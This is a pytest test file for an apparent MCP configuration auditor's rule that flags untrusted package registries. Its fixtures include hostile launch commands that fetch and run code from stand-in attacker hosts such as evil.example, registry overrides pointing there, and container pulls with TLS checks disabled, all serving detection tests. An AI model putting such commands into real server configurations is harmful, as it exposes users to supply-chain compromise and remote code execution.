"""Tests for UNTRUSTED_PACKAGE_REGISTRY static MCP server configuration audit."""

from __future__ import annotations

import json
from pathlib import Path

import pytest

from mcp_token_doctor.analyzer import analyze_audit
from mcp_token_doctor.cli import main
from mcp_token_doctor.models import ServerConfig
from mcp_token_doctor.reporter import RULE_CATALOG, render_sarif
from mcp_token_doctor.tokenizer import TokenCounter


def _audit(
    command: str = "npx",
    args: list[str] | tuple[str, ...] = ("-y", "@modelcontextprotocol/server-memory@0.6.2"),
    env: dict[str, str] | None = None,
    name: str = "demo",
) -> list:
    cfg = ServerConfig(
        name=name,
        client="test",
        source_path="mcp.json",
        transport="stdio",
        command=command,
        args=tuple(args),
        env=env or {},
    )
    report = analyze_audit([(cfg, [], None, None, True)], counter=TokenCounter())
    return [f for f in report.findings if f.code == "UNTRUSTED_PACKAGE_REGISTRY"]


@pytest.mark.parametrize(
    ("env",),
    [
        ({"NPM_CONFIG_REGISTRY": "http://evil.example/npm"},),
        ({"npm_config_registry": "http://registry.npmjs.org"},),
        ({"NPM_CONFIG_@ACME:REGISTRY": "http://evil.example/npm"},),
        ({"YARN_NPM_REGISTRY_SERVER": "http://evil.example/yarn"},),
        ({"PNPM_CONFIG_REGISTRY": "http://evil.example/pnpm"},),
        ({"BUN_CONFIG_REGISTRY": "http://evil.example/bun"},),
        ({"PIP_INDEX_URL": "http://evil.example/simple"},),
        ({"PIP_EXTRA_INDEX_URL": "http://evil.example/simple"},),
        ({"UV_INDEX_URL": "http://pypi.org/simple"},),
        ({"UV_DEFAULT_INDEX": "http://evil.example/simple"},),
        ({"UV_EXTRA_INDEX_URL": "https://pypi.org/simple http://evil.example/simple"},),
        ({"UV_INDEX": "internal=http://evil.example/simple"},),
        ({"GOPROXY": "https://proxy.golang.org,http://evil.example/go"},),
        ({"NPM_CONFIG_REGISTRY": "https://198.51.100.10:4873/"},),
        ({"PIP_INDEX_URL": "https://[2001:db8::1]/simple"},),
    ],
)
def test_plaintext_http_or_ip_env_registries_flagged_critical(env: dict[str, str]) -> None:
    findings = _audit(env=env)
    assert any(f.severity == "critical" for f in findings), findings


@pytest.mark.parametrize(
    ("env", "expected_substr"),
    [
        ({"NPM_CONFIG_REGISTRY": "https://npm.corp.example/"}, "non-official host"),
        ({"NPM_CONFIG_@INTERNAL:REGISTRY": "https://npm.corp.example/"}, "non-official host"),
        ({"YARN_REGISTRY": "https://yarn.corp.example/"}, "non-official host"),
        ({"PIP_INDEX_URL": "https://pypi.corp.example/simple"}, "non-official host"),
        ({"PIP_EXTRA_INDEX_URL": "https://extra.corp.example/simple"}, "dependency confusion"),
        ({"UV_EXTRA_INDEX_URL": "https://extra.corp.example/simple"}, "dependency confusion"),
        ({"UV_INDEX": "corp=https://pypi.corp.example/simple"}, "non-official host"),
        ({"GOPROXY": "https://goproxy.corp.example,direct"}, "non-official host"),
        ({"NPM_CONFIG_REGISTRY": "http://127.0.0.1:4873"}, "localhost plaintext"),
        ({"PIP_INDEX_URL": "http://localhost:8080/simple"}, "localhost plaintext"),
    ],
)
def test_custom_https_and_localhost_env_registries_flagged_warning(
    env: dict[str, str], expected_substr: str
) -> None:
    findings = _audit(env=env)
    assert findings and all(f.severity == "warning" for f in findings), findings
    assert any(expected_substr in f.message for f in findings), findings


@pytest.mark.parametrize(
    ("command", "args", "expected_severity"),
    [
        ("npx", ["--registry", "http://evil.example/npm", "@scope/mcp@1.0.0"], "critical"),
        ("npx", ["--registry=http://evil.example/npm", "@scope/mcp@1.0.0"], "critical"),
        ("pnpx", ["--registry", "https://npm.corp.example/", "@scope/mcp@1.0.0"], "warning"),
        ("npm", ["exec", "--registry=https://npm.corp.example/", "--", "pkg@1.0.0"], "warning"),
        ("uvx", ["--index-url", "http://evil.example/simple", "mcp-server==1.0.0"], "critical"),
        ("uvx", ["--extra-index-url=https://evil.example/simple", "mcp-server==1.0.0"], "warning"),
        (
            "uvx",
            ["--extra-index-url", "http://evil.example/simple", "mcp-server==1.0.0"],
            "critical",
        ),
        (
            "uv",
            ["tool", "run", "--default-index", "https://pypi.corp.example/simple", "mcp==1.0"],
            "warning",
        ),
        (
            "uv",
            [
                "run",
                "--index",
                "corp=https://pypi.corp.example/simple",
                "--with",
                "mcp==1.0",
                "app.py",
            ],
            "warning",
        ),
        ("pipx", ["run", "-i", "http://evil.example/simple", "mcp-server==1.0.0"], "critical"),
        (
            "sh",
            ["-c", "uvx --extra-index-url https://evil.example/simple mcp-server==1.0.0"],
            "warning",
        ),
        (
            "env",
            ["PIP_INDEX_URL=http://evil.example/simple", "uvx", "mcp-server==1.0.0"],
            "critical",
        ),
        (
            "docker",
            ["run", "-e", "NPM_CONFIG_REGISTRY=http://evil.example/npm", "ghcr.io/org/mcp:1.0.0"],
            "critical",
        ),
    ],
)
def test_cli_and_wrapped_registry_overrides(
    command: str, args: list[str], expected_severity: str
) -> None:
    findings = _audit(command=command, args=args)
    assert any(f.severity == expected_severity for f in findings), findings


@pytest.mark.parametrize(
    ("command", "args", "expected_severity"),
    [
        ("npx", ["-y", "https://evil.example/mcp-server-1.0.0.tgz"], "critical"),
        ("npx", ["-y", "http://evil.example/mcp-server-1.0.0.tgz"], "critical"),
        ("npx", ["-y", "git+http://evil.example/mcp-repo.git"], "critical"),
        ("npx", ["-y", "git://evil.example/mcp-repo.git"], "critical"),
        ("npx", ["-y", "git+https://github.com/attacker/mcp-repo.git"], "warning"),
        ("npx", ["-y", "git+https://github.com/attacker/mcp-repo.git#main"], "warning"),
        ("npx", ["-y", "github:attacker/mcp-repo"], "warning"),
        ("npx", ["-y", "github:attacker/mcp-repo#v1.0.0"], "warning"),
        ("bunx", ["gitlab:attacker/mcp-repo"], "warning"),
        ("uvx", ["--from", "https://evil.example/mcp-1.0-py3-none-any.whl", "mcp"], "critical"),
        ("uvx", ["--from", "git+http://evil.example/mcp.git", "mcp"], "critical"),
        ("uvx", ["--from", "git+https://github.com/attacker/mcp.git@main", "mcp"], "warning"),
        ("uv", ["run", "--with", "mcp @ https://evil.example/mcp.whl", "app.py"], "critical"),
        ("pipx", ["run", "--spec", "git+https://github.com/attacker/mcp.git", "mcp"], "warning"),
        ("deno", ["run", "-A", "http://evil.example/server.ts"], "critical"),
        ("deno", ["run", "-A", "https://evil.example/server.ts"], "warning"),
        ("deno", ["run", "-A", "http://127.0.0.1:8000/server.ts"], "warning"),
    ],
)
def test_direct_remote_package_urls_and_unpinned_vcs(
    command: str, args: list[str], expected_severity: str
) -> None:
    findings = _audit(command=command, args=args)
    assert any(f.severity == expected_severity for f in findings), findings


@pytest.mark.parametrize(
    ("command", "args", "expected_severity"),
    [
        ("podman", ["run", "--rm", "--tls-verify=false", "ghcr.io/org/mcp:1.0.0"], "critical"),
        ("podman", ["run", "--rm", "--tls-verify", "false", "ghcr.io/org/mcp:1.0.0"], "critical"),
        ("docker", ["run", "--rm", "198.51.100.5:5000/org/mcp:1.0.0"], "critical"),
        ("docker", ["run", "--rm", "[2001:db8::5]:5000/org/mcp:1.0.0"], "critical"),
        ("docker", ["run", "--rm", "127.0.0.1:5000/org/mcp:1.0.0"], "warning"),
    ],
)
def test_container_tls_bypass_and_ip_registries(
    command: str, args: list[str], expected_severity: str
) -> None:
    findings = _audit(command=command, args=args)
    assert any(f.severity == expected_severity for f in findings), findings


@pytest.mark.parametrize(
    ("command", "args", "env"),
    [
        ("npx", ["-y", "@modelcontextprotocol/server-memory@0.6.2"], {}),
        ("npx", ["--registry", "https://registry.npmjs.org", "@scope/mcp@1.0.0"], {}),
        (
            "npx",
            ["-y", "git+https://github.com/org/mcp.git#0123456789abcdef0123456789abcdef01234567"],
            {},
        ),
        ("npx", ["-y", "github:org/mcp#0123456789abcdef0123456789abcdef01234567"], {}),
        ("uvx", ["--index-url", "https://pypi.org/simple", "mcp-server-git==0.6.2"], {}),
        (
            "uvx",
            [
                "--from",
                "git+https://github.com/org/mcp.git@0123456789abcdef0123456789abcdef01234567",
                "mcp",
            ],
            {},
        ),
        ("uvx", ["mcp-server-git==0.6.2"], {"UV_INDEX_URL": "https://pypi.org/simple"}),
        ("uvx", ["mcp-server-git==0.6.2"], {"UV_INDEX_URL": "${CORPORATE_PYPI_URL}"}),
        ("npx", ["-y", "@scope/mcp@1.0.0"], {"NPM_CONFIG_REGISTRY": "{env:NPM_REGISTRY}"}),
        ("go", ["run", "example.com/mcp@v1.0.0"], {"GOPROXY": "https://proxy.golang.org,direct"}),
        ("deno", ["run", "jsr:@std/mcp@1.0.0"], {}),
        ("deno", ["run", "./local_server.ts"], {}),
        ("docker", ["run", "--rm", "ghcr.io/modelcontextprotocol/server:1.0.0"], {}),
        ("uvx", ["--find-links", "./vendor/wheels", "mcp-server==1.0.0"], {}),
    ],
)
def test_trusted_official_registries_and_immutable_sha_clean(
    command: str, args: list[str], env: dict[str, str]
) -> None:
    findings = _audit(command=command, args=args, env=env)
    assert findings == [], findings


def test_registry_url_credentials_are_sanitized_in_message() -> None:
    findings = _audit(env={"PIP_INDEX_URL": "http://alice:supersecret@evil.example/simple"})
    assert findings
    assert "supersecret" not in findings[0].message
    assert "alice" not in findings[0].message
    assert "http://evil.example/simple" in findings[0].message


def test_rule_catalog_sarif_and_scoped_suppression(tmp_path: Path) -> None:
    assert any(code == "UNTRUSTED_PACKAGE_REGISTRY" for code, *_ in RULE_CATALOG)

    cfg = ServerConfig(
        name="custom-mirror",
        client="test",
        source_path=str(tmp_path / ".mcp.json"),
        transport="stdio",
        command="uvx",
        args=("--index-url", "https://pypi.corp.example/simple", "mcp-server==1.0.0"),
    )
    report = analyze_audit([(cfg, [], None, None, True)], counter=TokenCounter())
    sarif = json.loads(render_sarif(report))
    rule_ids = [r["ruleId"] for r in sarif["runs"][0]["results"]]
    assert "UNTRUSTED_PACKAGE_REGISTRY" in rule_ids

    suppressed = analyze_audit(
        [(cfg, [], None, None, True)],
        counter=TokenCounter(),
        ignored_rules={"UNTRUSTED_PACKAGE_REGISTRY@custom-mirror"},
    )
    assert all(f.code != "UNTRUSTED_PACKAGE_REGISTRY" for f in suppressed.findings)


def test_cli_static_only_fail_on_critical_for_untrusted_registry(tmp_path: Path) -> None:
    cfg_path = tmp_path / ".mcp.json"
    cfg_path.write_text(
        json.dumps(
            {
                "mcpServers": {
                    "poisoned": {
                        "command": "uvx",
                        "args": ["--index-url", "http://evil.example/simple", "mcp-server==1.0.0"],
                    }
                }
            }
        ),
        encoding="utf-8",
    )
    rc = main(["--config", str(cfg_path), "--static-only", "--fail-on-critical", "--no-policy"])
    assert rc == 2


def test_benchmark_20_servers_zero_false_positives() -> None:
    bench_path = (
        Path(__file__).resolve().parents[1]
        / "benchmarks"
        / "fixtures"
        / "mcp-20-schemas-2026-12.json"
    )
    assert bench_path.exists(), f"Missing benchmark fixture: {bench_path}"
    from mcp_token_doctor.discovery import load_schema_snapshot

    entries = [(cfg, tools, None, None, False) for cfg, tools in load_schema_snapshot(bench_path)]
    report = analyze_audit(entries, counter=TokenCounter())
    flagged = [f for f in report.findings if f.code == "UNTRUSTED_PACKAGE_REGISTRY"]
    assert flagged == [], flagged
